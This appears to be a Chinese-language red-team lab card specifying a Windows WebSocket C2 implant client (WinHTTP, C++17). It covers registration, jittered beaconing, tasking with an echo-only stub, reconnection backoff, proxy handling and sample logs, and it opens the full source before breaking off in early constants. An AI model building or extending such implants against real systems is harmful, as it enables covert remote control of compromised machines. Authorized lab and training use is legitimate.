# WebSocket C2 收发（WinHTTP）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 8/10/11 x64 ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x 工具集）`cl`、Windows SDK 10.0.22621（`winhttp.h`、`winhttp.lib`、`shell32.lib`）、系统自带 `winhttp.dll`（WinHTTP WebSocket API，Windows 8 及以上） ｜ 前提与权限：仅已授权隔离靶场或单机回环；本机可出站访问 `<C2_HOST>:<C2_PORT>`；靶场服务端按 [API契约](../server/API契约.md) 第 10.2 节在 `wss://<C2_HOST>:<C2_PORT><URI>/ws` 提供 WebSocket 端点，且服务端证书被本机系统信任库信任（自签测试 CA 先导入测试机“受信任的根证书颁发机构”，做法见 R-C2X-57）；普通用户权限即可，不写注册表、不安装服务、不创建服务 ｜ 动作：用 WinHTTP 依次调用 WinHttpOpen → WinHttpConnect → WinHttpOpenRequest(GET) → WinHttpSetOption(WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET) → WinHttpSendRequest → WinHttpReceiveResponse（检查 101）→ WinHttpWebSocketCompleteUpgrade → WinHttpWebSocketSend / WinHttpWebSocketReceive（接收线程）→ WinHttpWebSocketClose，按 `<FRAME_ENCODING>` 用文本帧或二进制长度前缀帧发送信封，按 `interval ± jitter` 发 beacon，处理心跳、关闭码、断线重连退避与代理 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI>`、`<AUTH_TOKEN>`、`<SESSION_ID>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<MAX_FRAME>`、`<FRAME_ENCODING>`、`<PROXY_URL>` ｜ 证据状态：文档核对

## 用途、输入与输出

本卡是自研 WebSocket C2 客户端（植入体侧）的最小可编译骨架，对应需求行 R-C2X-08，与 [协议与帧格式约定](../协议与帧格式约定.md)（D03）和 [server/API契约](../server/API契约.md)（D04）第 10.2 节对齐，与按 D04 实现 `/ws` 端点的自研服务端卡配对。程序流程：读取并合并配置 → `WinHttpOpen` 建会话（按代理配置选择 `NO_PROXY`、`AUTOMATIC_PROXY` 或显式代理）→ `WinHttpSetTimeouts` → `WinHttpConnect` → `WinHttpOpenRequest(GET, <URI>/ws, WINHTTP_FLAG_SECURE)` → `WinHttpSetOption(WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET)` → `WinHttpSendRequest` → `WinHttpReceiveResponse` → `WinHttpQueryHeaders` 检查状态码 `101` → `WinHttpWebSocketCompleteUpgrade` 取得 WebSocket 句柄 → 设置协议层保活间隔 → 启动接收线程执行 `WinHttpWebSocketReceive` 循环 → 主线程发首帧 `register`（文本帧）并在 10 秒内等 `register` 响应 → 采用服务端回显的 `sid`/`interval`/`jitter`/`max_frame` → 会话循环：按 `interval ×（1 ± jitter/100）` 发送 `beacon` 信封 → 在本轮等待窗口内处理到达的 `task`/`ack`/`error` → 任务交给内置 echo 骨架并回 `result` 信封 → 休眠到下一轮 → 连接结束（对端 Close、错误、Ctrl+C）时 `WinHttpWebSocketClose` 完成关闭握手、回收接收线程与句柄 → 需要时按指数退避重连。

任务执行在本卡中是**占位骨架**：只内置 `echo`（把 `args` 用单个空格拼接为输出，`rc=0`、`err=E_OK`），其他命令不创建进程、不执行，返回 `rc=1`、`err=E_ARG` 与说明文本；真正的命令执行由 R-C2X-130 接入，替换 `deliver_task` 中的 echo 分支即可，WebSocket 收发、帧编码、心跳与重连逻辑不变。

边界：仅用于已授权隔离靶场或单机回环；编译默认值只指向 `127.0.0.1:8443` 与示例 URI `/api/v1`，文中不含真实 C2 地址、真实令牌、凭据与密钥；`<AUTH_TOKEN>` 只从 `CSKF_AUTH_TOKEN` 环境变量或未入库的本地配置文件读取，不接受命令行参数，也没有编译期默认宏；程序只读配置文件，不写磁盘文件（日志写 `stderr`），不写注册表、不安装服务、不调用 `CreateProcess`；TLS 只用系统信任库校验服务端证书（自签测试 CA 先导入测试机“受信任的根证书颁发机构”，做法见 R-C2X-57），不提供跳过校验的开关。

### WinHTTP WebSocket 前提与 D03/D04 对齐

**版本前提**：Windows 8 / 10 / 11 x64。`WinHttpWebSocketCompleteUpgrade`、`WinHttpWebSocketSend`、`WinHttpWebSocketReceive`、`WinHttpWebSocketClose`、`WinHttpWebSocketShutdown`、`WinHttpWebSocketQueryCloseStatus` 与 `WINHTTP_WEB_SOCKET_*` 常量自 Windows 8 起由系统 `winhttp.dll` 提供，头文件 `winhttp.h`、导入库 `winhttp.lib`（`CommandLineToArgvW` 另需 `shell32.lib`）。`WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY` 自 Windows 8.1 起支持，Windows 8 上 `WinHttpOpen` 失败时程序退回 `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` 并记 `WARN proxy.mode`。`WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL` 默认 30000 ms、最小 15000 ms，低于下限返回 `ERROR_INVALID_PARAMETER`（87）；`WINHTTP_OPTION_WEB_SOCKET_CLOSE_TIMEOUT` 默认 10 秒。

**与 D04 第 10.2 节对齐**：

- 握手：`GET <URI>/ws HTTP/1.1`，`Host: <C2_HOST>:<C2_PORT>`，`Upgrade: websocket`，`Connection: Upgrade`，`Sec-WebSocket-Key`（16 字节随机数的 Base64），`Sec-WebSocket-Version: 13`。程序在 `WinHttpSendRequest` 之前对请求句柄设置 `WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET`，上述 WebSocket 握手头与 `Sec-WebSocket-Key` 由 WinHTTP 栈自动补齐，`Sec-WebSocket-Accept` 也由栈校验；源码不手工添加 `Upgrade`/`Connection`/`Sec-WebSocket-*`，只按鉴权方式追加 `Authorization`。不要同时手工写这些头：重复或冲突的握手头会让服务端返回 400 或升级失败。只有 `WinHttpQueryHeaders` 读到 `101` 才调用 `WinHttpWebSocketCompleteUpgrade`；其它状态码视为握手未完成，读完（最多 64 KiB）错误体后按状态码与 `error` 信封分类。
- 鉴权：`--auth-mode header`（默认）在握手请求头带 `Authorization: Bearer <AUTH_TOKEN>`，令牌校验失败时服务端在升级前返回 `401` + `error` 信封 `E_AUTH`，程序记 `handshake.rejected`、退出码 4、不重试；`--auth-mode first-frame` 不带 `Authorization`，首帧 register JSON 里带 `"token":"<AUTH_TOKEN>"`，失败时服务端回 `error` 信封并以关闭码 `1008` 关闭，程序记 `register.rejected` 或 `close.received`（1008 → `E_AUTH`），退出 4。
- 首帧 register：无论哪种鉴权方式，升级成功后的第一条业务消息都是 register JSON 对象（字段同 D04 第 3.1 节：`v`、`implant_id`、`hostname`、`username`、`os`、`arch`、`pid`、`interval`、`jitter`；first-frame 模式另带 `token`），必须用文本帧发送，本身不是 D03 信封。服务端以一条文本帧返回 register 响应 JSON（`v`、`sid`、`interval`、`jitter`、`max_frame`、`server_ts`、`lease_seconds`），程序校验后采用服务端回显的 `sid`/`interval`/`jitter`/`max_frame`；10 秒内没有收到有效响应记 `register.timeout`（`E_TIMEOUT`）并按重连处理，响应字段非法或缺失记 `register.invalid`（`E_VERIFY`）退出 3；注册阶段收到二进制消息记 `register.unexpected` 后忽略。
- 帧承载：文本帧（opcode `0x1`）载荷是一条完整信封的 UTF-8 JSON（D03 方案 A）；二进制帧（opcode `0x2`）载荷是 `4 字节大端长度 N` + `N 字节信封 UTF-8 JSON`（D03 第 2、4.2 节方案 B），一条二进制消息可依次承载多条完整帧或半帧。发送侧由 `<FRAME_ENCODING>` 选择：`json`（默认）发文本帧，`length-prefix` 发二进制长度前缀帧；接收侧两种都解析，不受 `<FRAME_ENCODING>` 限制（D04 第 10.2 节规定服务端统一以文本帧发信封、客户端两种均可发）。客户端到服务端的帧由 WinHTTP 栈按 RFC 6455 第 5.1 节自动掩码，服务端帧不带掩码，本卡不手工处理掩码位。二进制接收按 D03 第 2.2 节循环切分：长度前缀不足 4 字节或载荷不足 `N` 字节时保留缓冲等后续消息；`N=0` 记 `frame.invalid`（`E_FRAME`）并以 `1002` 主动关闭；`N > <MAX_FRAME>` 以 `1009` 主动关闭并记 `E_FRAME`；连接结束时残留半帧丢弃并记 `frame.truncated`（`E_NET`）。
- 分片与重组：`task` 信封允许 `total>1`（`enc` 为 `utf8` 或 `b64`，`json` 不允许分片），按 `(sid, tid)` 建重组缓冲、按 `seq` 升序拼接，`total` 上限 1024、单任务重组载荷上限 64 MiB、超时 120 秒；超时、超限、头字段冲突或重复 `seq` 载荷不同时丢弃该缓冲并回 `error` 信封（`E_TIMEOUT`/`E_FRAG`/`E_VERIFY`）。`result` 和 `error` 固定单分片 `seq=0`、`total=1`；出站信封超过 `<MAX_FRAME>` 记 `frame.too_large` 退出 3，本卡不做结果分片。
- 心跳与超时：协议层用 `WinHttpSetOption(hWebSocket, WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL, &30000, sizeof(DWORD))` 让 WinHTTP 栈按 30 秒间隔发送保活；Ping（`0x9`）/Pong（`0xA`）控制帧由栈内部处理，`WINHTTP_WEB_SOCKET_BUFFER_TYPE` 没有 Ping/Pong 取值，不会出现在 `WinHttpWebSocketReceive` 的返回类型中，本卡不手工发 Ping/Pong。应用层心跳是每轮 `beacon` 信封（默认 `60 ± 20%` 秒）；`beacon` 后用本地截止时间等待 `task`/`ack`/`error`，默认窗口 `--recv-wait-ms 2000` 毫秒，窗口内无消息就是本轮无任务（等价 HTTP `204` 语义，不记错误、不产生帧）；窗口有消息则继续处理直到窗口结束或收到对端 Close。休眠期间到达的消息留在接收队列，下一轮等待窗口会被优先取出处理，晚到的任务不会丢失，只延后到下一轮。握手阶段受 `WinHttpSetTimeouts` 的 5s/5s/10s/15s 约束；升级后的同步 `WinHttpWebSocketReceive` 阻塞在接收线程里，不能用 `WinHttpSetTimeouts` 取消，主线程以本地截止时间判断本轮结束，退出时用 `WinHttpWebSocketClose` 让挂起的 Receive 返回 `ERROR_WINHTTP_OPERATION_CANCELLED` 后回收线程。
- 关闭握手：收到对端 Close 时接收线程调用 `WinHttpWebSocketQueryCloseStatus` 取关闭码与原因（原因缓冲 124 字节），主线程按关闭码映射记录 `close.received`，再调用 `WinHttpWebSocketClose(1000)` 回应（若本端尚未发过 Close）；主动关闭（协议错误 `1002`、超限 `1009`、正常停止）直接调用 `WinHttpWebSocketClose` 并带对应关闭码。`WinHttpWebSocketClose` 只发 Close 帧、不释放句柄，之后必须 `WinHttpCloseHandle(hWebSocket)`，再关闭请求/连接句柄。
- 断线重连退避：连接异常结束后按 1s、2s、4s、8s、16s（每次翻倍，函数上限 60s；连续 6 次失败即退出，实际最长用到 16s）加 0–250 ms 随机抖动等待重连，等待按 100 ms 分片以响应 Ctrl+C；只有完成过至少一轮 `beacon` + 等待窗口的连接才把连续失败计数清零；连续 6 次失败记 `ws.fatal` 并按最后一次的短码分类退出（1–4，无法分类时为 2）。`1008`（策略违规）、`401`/`403`/`407` 等鉴权与权限错误不重连，直接退出 4；TLS 校验失败（`ERROR_WINHTTP_SECURE_FAILURE`）直接退出 3。
- 代理设置：默认用 `WinHttpOpen(..., WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, ...)` 跟随系统/用户代理与 PAC（Windows 8 回退 `DEFAULT_PROXY`）；`<PROXY_URL>` 非空或用 `--proxy-url` 显式指定时，在会话句柄上调用 `WinHttpSetOption(hSession, WINHTTP_OPTION_PROXY, &WINHTTP_PROXY_INFO, sizeof(WINHTTP_PROXY_INFO))`，`dwAccessType = WINHTTP_ACCESS_TYPE_NAMED_PROXY`、`lpszProxy` 指向宽字符 `http://host[:port]`；`--no-proxy` 用 `WINHTTP_ACCESS_TYPE_NO_PROXY` 强制直连。WinHTTP 只支持 CERN 风格的 HTTP 代理（到目标 HTTPS 的 CONNECT 隧道），**不支持 SOCKS**，本卡也不支持 `user:pass@` 代理认证与 `https://` 代理 URL，出现这些写法退出 1（`E_ARG`）；需要认证的代理会表现为 HTTP `407` 或 `ERROR_WINHTTP_LOGIN_FAILURE`（12015），程序退出 4。

**需求行关键词与本卡实现的对应**：

| 需求行关键词 | 本卡落实 |
| --- | --- |
| `WinHttpWebSocketCompleteUpgrade` | `connect_and_upgrade()`：`WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET` → `WinHttpSendRequest` → `WinHttpReceiveResponse` → 状态码 `101` → `WinHttpWebSocketCompleteUpgrade`，随后关闭原请求句柄 |
| `WinHttpWebSocketSend/Receive` | 主线程 `ws_send_message()` 调 `WinHttpWebSocketSend`；接收线程 `ws_receiver()` 循环调 `WinHttpWebSocketReceive`，按 `WINHTTP_WEB_SOCKET_BUFFER_TYPE` 聚合分片与消息 |
| `WinHttpWebSocketClose` | `cleanup()` 与超限/协议错误分支调 `WinHttpWebSocketClose`，随后 `WinHttpCloseHandle` |
| 文本/二进制帧选择 | `<FRAME_ENCODING>`：`json` → `WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE` 文本帧；`length-prefix` → `WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE` 4 字节长度前缀帧；接收按帧类型自动识别 |
| 心跳 | `WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL`（30000 ms）协议保活 + 应用层 `beacon`（`<BEACON_INTERVAL> ± <JITTER>`） |
| 断线重连 | `backoff_sleep()` 指数退避（1/2/4/8/16 s + 抖动，函数上限 60 s）；`run_loop()` 连续 6 次失败退出 |
| 代理设置 | `WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY` / `WinHttpSetOption(WINHTTP_OPTION_PROXY)`（`<PROXY_URL>`）/ `NO_PROXY`，以及 407 与 12015 处理 |

输入：

- 配置：10 个占位符（见下表），按 D02 优先级 `命令行 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并。配置文件路径按 `--config` > `CSKF_CONFIG` > `./cskf.json`（宏 `CSKF_CONFIG_DEFAULT`）解析；显式指定但不可读退出 1，默认路径不存在则跳过文件层；配置文件超过 1 MiB、带 BOM、非 UTF-8、JSON 畸形、重复键或顶层非对象退出 3（`E_JSON`）；已知字段类型不符退出 3（`E_VERIFY`）；未知字段忽略并记 `WARN config.ignored_fields`。
- 命令行：`--config <path>`、`--c2-host`、`--c2-port`、`--uri`、`--session-id`、`--beacon-interval`、`--jitter`、`--max-frame`、`--frame-encoding`、`--proxy-url`、`--no-proxy`、`--auth-mode header|first-frame`，以及本卡自定义的自检参数 `--max-beacons N`（完成 N 轮 beacon 后退出 0，0 表示持续运行）、`--recv-wait-ms <100..60000>`（每轮 beacon 后的等待窗口，默认 2000）、`--help`。
- 服务端：`wss://<C2_HOST>:<C2_PORT><URI>/ws`（D04 第 10.2 节；`<URI>` 末尾的 `/` 会被去掉再拼 `/ws`，默认 `<URI>` `/api/v1` 对应 `/api/v1/ws`）。D04 不提供明文 `ws://`，程序统一用 `WINHTTP_FLAG_SECURE` 走 TLS，由系统信任库校验证书。

输出：

- 网络：握手请求 `GET <URI>/ws`（自动附带 `Upgrade: websocket`、`Connection: Upgrade`、`Sec-WebSocket-Key`、`Sec-WebSocket-Version: 13`，header 模式另带 `Authorization: Bearer <AUTH_TOKEN>`）；首帧 register JSON 文本帧；每轮 `beacon` 信封 `{"v":1,"type":"beacon","sid":...,"tid":"","seq":0,"total":1,"enc":"json","ts":...,"data":{"status":"idle","load":0,"last_rc"?:...}}`；`result` 信封 `{"v":1,"type":"result","sid":...,"tid":...,"seq":0,"total":1,"enc":"utf8","ts":...,"rc":0|1,"err":"E_OK"|"E_ARG","data":...}`；发现非法 `task` 时回 `error` 信封；停止或异常时发 Close 帧（1000/1002/1009）。
- 日志：JSON Lines 写到 `stderr`（每行一个对象，UTF-8 无 BOM，字段按 D02 第 4 节：`ts`、`level`、`component` 固定为 `implant`、`event`、`session_id`、`task_id`、`rc`、`msg`，可选 `err`、`remote_addr`、`bytes`、`duration_ms`）；`msg` 截断到 256 字节，不写 `Authorization` 头、令牌原文与完整载荷；日志级别不提供配置，`DEBUG` 及以上全部输出。
- 退出码：`0` 成功退出（`--max-beacons` 达到或 Ctrl+C/Ctrl+Break 正常停止），`1` 参数/配置错误（`E_ARG`、`E_NOT_FOUND`），`2` 网络错误或远端不可用（`E_NET`、`E_TIMEOUT`、`E_RATE_LIMIT`、`E_INTERNAL`），`3` 校验/解析/帧错误（`E_VERIFY`、`E_FRAME`、`E_JSON`、`E_VERSION`、`E_TYPE`、`E_FRAG`），`4` 权限/鉴权失败（`E_AUTH`、`E_PERM`）。

### 占位符、行内映射与配置注入

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 |
| --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` |
| `<C2_PORT>` | uint16，默认 `8443` | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` |
| `<URI>` | string，默认 `/api/v1`，以 `/` 开头 | `uri` | `CSKF_URI` | `CSKF_URI_DEFAULT` |
| `<AUTH_TOKEN>` | secret，无默认（必填，16–256 字符） | `auth_token` | `CSKF_AUTH_TOKEN` | 禁止（不提供宏） |
| `<SESSION_ID>` | string，默认 `a1b2c3d4e5f60718`（16 位小写十六进制或 `""`） | `session_id` | `CSKF_SESSION_ID` | `CSKF_SESSION_ID_DEFAULT` |
| `<BEACON_INTERVAL>` | uint32 秒，默认 `60`（1–86400） | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT` |
| `<JITTER>` | int 百分比，默认 `20`（0–90） | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT` |
| `<MAX_FRAME>` | uint32 字节，默认 `1048576`（1024–4194304） | `max_frame` | `CSKF_MAX_FRAME` | `CSKF_MAX_FRAME_DEFAULT` |
| `<FRAME_ENCODING>` | enum，本卡默认 `json`（`json` 或 `length-prefix`） | `frame_encoding` | `CSKF_FRAME_ENCODING` | `CSKF_FRAME_ENCODING_DEFAULT` |
| `<PROXY_URL>` | url，本卡默认 `""`（空=跟随系统代理） | `proxy_url` | `CSKF_PROXY_URL` | `CSKF_PROXY_URL_DEFAULT` |

两处与 D02 表默认值的差异（按 D03 第 8.3 节在此写明）：

- `<FRAME_ENCODING>`：D02 写“按通道（见 D03 第 4 节）”，D03 第 4.3 节对 WebSocket 允许文本帧或二进制帧；本卡发送侧默认 `json`（文本帧，与服务端统一发送的帧型一致），设为 `length-prefix` 时改发二进制长度前缀帧；接收侧两者都收，两端无需同时改配置，服务端按帧类型识别。
- `<PROXY_URL>`：D02 默认值 `http://127.0.0.1:8080` 与 `https://`/`socks5://`/`socks5h://` 写法在本卡改为默认空串（跟随系统代理）且只接受 `http://host[:port]`。原因：WinHTTP 的命名代理只支持 HTTP 代理、不支持 SOCKS，空默认避免未开代理的测试机全部连向 `127.0.0.1:8080`；`http://127.0.0.1:8080` 作为隔离靶场的显式示例值保留，需要在 `--proxy-url`、`CSKF_PROXY_URL` 或配置 `proxy_url` 中显式填写。`https://`、`socks5://`、`socks5h://`、`user:pass@`、路径与查询串均退出 1（`E_ARG`）；代理认证未实现，需要认证的代理会以 HTTP `407` 或 `ERROR_WINHTTP_LOGIN_FAILURE`（12015）退出 4。

`<AUTH_TOKEN>` 只从 `CSKF_AUTH_TOKEN` 或未入库的本地配置文件 `auth_token` 字段读取，不接受命令行参数，也没有编译期默认宏，禁止写入源码、日志与提交记录；长度 16–256，字符集 `[A-Za-z0-9._~-]`（可用 `openssl rand -hex 16` 生成 32 字符）。`<SESSION_ID>` 在 register 成功后以服务端签发的 `sid` 为准，配置值只用于注册前的日志与预检。

配置文件示例（`auth_token` 留空，令牌运行时用 `CSKF_AUTH_TOKEN` 注入；示例值均为隔离靶场值，不是可部署配置）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri": "/api/v1",
  "beacon_interval": 60,
  "jitter": 20,
  "max_frame": 1048576,
  "frame_encoding": "json",
  "session_id": "a1b2c3d4e5f60718",
  "proxy_url": "",
  "auth_token": ""
}
```
条件：仅用于已授权的隔离靶场或单机回环测试；`auth_token` 留空时必须用 `CSKF_AUTH_TOKEN` 覆盖；`proxy_url` 留空表示跟随系统代理，靶场要强制直连时加 `--no-proxy`，要指定代理时写 `http://127.0.0.1:8080` 这类 `http://host[:port]`；含真实令牌的配置文件不得入库。
检测/噪声：配置文件本身不是网络检测对象；若长期保存在磁盘上，Sysmon 11（FileCreate）只在创建/写入时留记录，需另行检查文件内容与权限；日志与配置不要放进版本库。

日志示例（实际字段与顺序；会话 ID、任务 ID、时间戳为虚构示例值；前 10 行是正常链路摘录，后 3 行是失败事件摘录，不表示连续发生）：

```jsonl
{"ts":"2026-12-22T08:00:00.101Z","level":"INFO","component":"implant","event":"config.loaded","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"config loaded: host=127.0.0.1 port=8443 uri=/api/v1 ws_path=/api/v1/ws frame_encoding=json auth_mode=header interval=60 jitter=20 max_frame=1048576 proxy=system token=***","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:00:00.104Z","level":"INFO","component":"implant","event":"proxy.mode","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"proxy mode: system proxy (AUTOMATIC_PROXY)","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:00:00.230Z","level":"INFO","component":"implant","event":"handshake.ok","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"WebSocket upgrade complete: path=/api/v1/ws auth_mode=header send_encoding=json keepalive_ms=30000","remote_addr":"127.0.0.1:8443","duration_ms":126}
{"ts":"2026-12-22T08:00:00.232Z","level":"INFO","component":"implant","event":"register.sent","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"first frame register sent","remote_addr":"127.0.0.1:8443","bytes":196}
{"ts":"2026-12-22T08:00:00.265Z","level":"INFO","component":"implant","event":"register.ok","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"registered: interval=60 jitter=20 max_frame=1048576","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:00:00.267Z","level":"INFO","component":"implant","event":"beacon.sent","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"beacon sent","remote_addr":"127.0.0.1:8443","bytes":128}
{"ts":"2026-12-22T08:00:06.270Z","level":"DEBUG","component":"implant","event":"beacon.sleep","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"sleep until next beacon","remote_addr":"127.0.0.1:8443","duration_ms":73120}
{"ts":"2026-12-22T08:01:31.500Z","level":"INFO","component":"implant","event":"beacon.sent","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"beacon sent","remote_addr":"127.0.0.1:8443","bytes":132}
{"ts":"2026-12-22T08:01:31.505Z","level":"INFO","component":"implant","event":"task.handled","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"task handled by echo skeleton: command=echo","remote_addr":"127.0.0.1:8443","bytes":171}
{"ts":"2026-12-22T08:01:31.508Z","level":"INFO","component":"implant","event":"result.ok","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"result acknowledged: task_state=completed","remote_addr":"127.0.0.1:8443","bytes":162}
{"ts":"2026-12-22T08:03:00.104Z","level":"WARN","component":"implant","event":"handshake.fail","session_id":"a1b2c3d4e5f60718","task_id":"","rc":2,"msg":"WinHttpSendRequest failed: 12029 ERROR_WINHTTP_CANNOT_CONNECT","err":"E_NET","remote_addr":"127.0.0.1:8443","duration_ms":2015}
{"ts":"2026-12-22T08:03:00.105Z","level":"INFO","component":"implant","event":"reconnect.backoff","session_id":"","task_id":"","rc":2,"msg":"reconnect backoff 1042 ms","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:03:00.110Z","level":"ERROR","component":"implant","event":"ws.fatal","session_id":"a1b2c3d4e5f60718","task_id":"","rc":2,"msg":"connection failed 6 times in a row; giving up","err":"E_NET","remote_addr":"127.0.0.1:8443"}
```
条件：日志输出到 `stderr`，分析时重定向到受控文件（仅当前用户可读写，用完删除）；每条一行完整 JSON，可用 `jq -c .` 校验；`beacon.sleep` 为 `DEBUG` 级，其余示例为 `INFO`/`WARN`/`ERROR`。
检测/噪声：日志是本机自产记录，不是系统遥测；排查时按 `event` 过滤（常见：`config.loaded`、`proxy.mode`、`proxy.configured`、`handshake.ok`、`handshake.rejected`、`handshake.fail`、`register.sent`、`register.ok`、`register.timeout`、`register.rejected`、`register.invalid`、`beacon.sent`、`task.handled`、`result.ok`、`result.partial`、`close.received`、`close.sent`、`ws.recv_fail`、`ws.send_fail`、`ws.fatal`、`ws.stop`、`reconnect.backoff`、`frame.invalid`、`frame.truncated`、`envelope.invalid`、`server.error`、`fatal`），`err` 字段只含短码与原因，不含令牌与载荷。

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `WebSocketC2.cpp`（UTF-8 无 BOM），不依赖卡内未给出的头文件或二进制；每段注释说明用途、参数含义、分支与失败处理。

```cpp
// WebSocketC2.cpp
// R-C2X-08 自研 WebSocket C2 客户端（WinHTTP，C++17 / MSVC x64）
// 调用链：WinHttpOpen -> WinHttpConnect -> WinHttpOpenRequest(GET)
//        -> WinHttpSetOption(WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET)
//        -> WinHttpSendRequest -> WinHttpReceiveResponse -> 检查状态码 101
//        -> WinHttpWebSocketCompleteUpgrade
//        -> WinHttpWebSocketSend / WinHttpWebSocketReceive（接收线程）-> WinHttpWebSocketClose
// 对端契约：R-C2X-D03（信封与长度前缀帧）、R-C2X-D04（§10.2 WebSocket 语义映射、§3 register JSON）。
// 安全边界：仅用于已授权隔离靶场或回环地址；编译默认值只指向 127.0.0.1:8443，不写真实地址与令牌。
// 配置来源：命令行 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏（R-C2X-D02 第 2、3、6 节）。

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <shellapi.h>

#include <algorithm>
#include <atomic>
#include <cerrno>
#include <chrono>
#include <condition_variable>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <deque>
#include <map>
#include <mutex>
#include <set>
#include <string>
#include <thread>
#include <utility>
#include <vector>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")

// ---------------------------------------------------------------------------
// 一、编译期默认值与运行常量
// 默认值只用于单机回环或隔离靶场（D02 第 2.2 / 2.6 节）；实际值按四层优先级合并。
// ---------------------------------------------------------------------------
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443
#endif
#ifndef CSKF_URI_DEFAULT
#define CSKF_URI_DEFAULT "/api/v1"
#endif
#ifndef CSKF_SESSION_ID_DEFAULT
#define CSKF_SESSION_ID_DEFAULT "a1b2c3d4e5f60718"
#endif
#ifndef CSKF_BEACON_INTERVAL_DEFAULT
#define CSKF_BEACON_INTERVAL_DEFAULT 60
#endif
#ifndef CSKF_JITTER_DEFAULT
#define CSKF_JITTER_DEFAULT 20
#endif
#ifndef CSKF_MAX_FRAME_DEFAULT
#define CSKF_MAX_FRAME_DEFAULT 1048576
#endif
#ifndef CSKF_FRAME_ENCODING_DEFAULT
#define CSKF_FRAME_ENCODING_DEFAULT "json"
#endif
// <PROXY_URL> 为空串时使用 WinHTTP 系统代理（AUTOMATIC_PROXY）；D02 表中的
// http://127.0.0.1:8080 只是隔离靶场显式代理示例，需要显式配置，不能作为默认值，
// 否则未开代理的测试机会全部连向 127.0.0.1:8080。
#ifndef CSKF_PROXY_URL_DEFAULT
#define CSKF_PROXY_URL_DEFAULT ""
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

namespace {

const wchar_t* kUserAgent = L"CSKF-Lab-WebSocket/1.0";  // WinHttpOpen 的 UA，出现在握手请求与代理日志中
const int kResolveTimeoutMs = 5000;     // DNS 解析超时（WinHttpSetTimeouts 的 nResolveTimeout）
const int kConnectTimeoutMs = 5000;     // TCP 建连 / TLS 握手超时（nConnectTimeout）
const int kSendTimeoutMs = 10000;       // 发送超时（nSendTimeout）
const int kReceiveTimeoutMs = 15000;    // 握手响应等待超时（nReceiveTimeout）
const int kRegisterTimeoutMs = 10000;   // 首帧 register 到 register 响应的本地截止时间（D04 §10.2：10 秒内）
const int kMaxConsecutiveFailures = 5;  // 连续失败连接达到该值后进程退出 2（E_NET / E_TIMEOUT）
const int kBackoffBaseMs = 1000;        // 重连退避基数（毫秒），按 2 的幂递增
const int kBackoffCapMs = 60000;        // 重连退避上限（毫秒）
const size_t kMaxConfigBytes = 1024 * 1024;          // 配置文件上限 1 MiB（D02）
const size_t kMaxEnvelopeBytes = 4u * 1024u * 1024u; // <MAX_FRAME> 硬上限 4 MiB（D02 / D03）
const long long kMaxReasmBytes = 67108864LL;         // 单任务重组载荷上限 64 MiB（D03）
const int kReasmTimeoutSec = 120;                    // 分片重组超时 120 秒（D03）
const size_t kRxChunk = 16384;                       // WinHttpWebSocketReceive 每次读取的缓冲区大小
const DWORD kKeepAliveMs = 30000;                    // 协议层 keep-alive 间隔；官方文档默认 30000、最小 15000

volatile LONG g_stop = 0;                 // Ctrl+C / Ctrl+Break / 关闭控制台时置 1，主循环分片检查
std::string g_remote;                     // 日志 remote_addr，仅 main 线程读写，形如 IP:端口

BOOL WINAPI ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT || ctrl_type == CTRL_CLOSE_EVENT) {
        g_stop = 1;
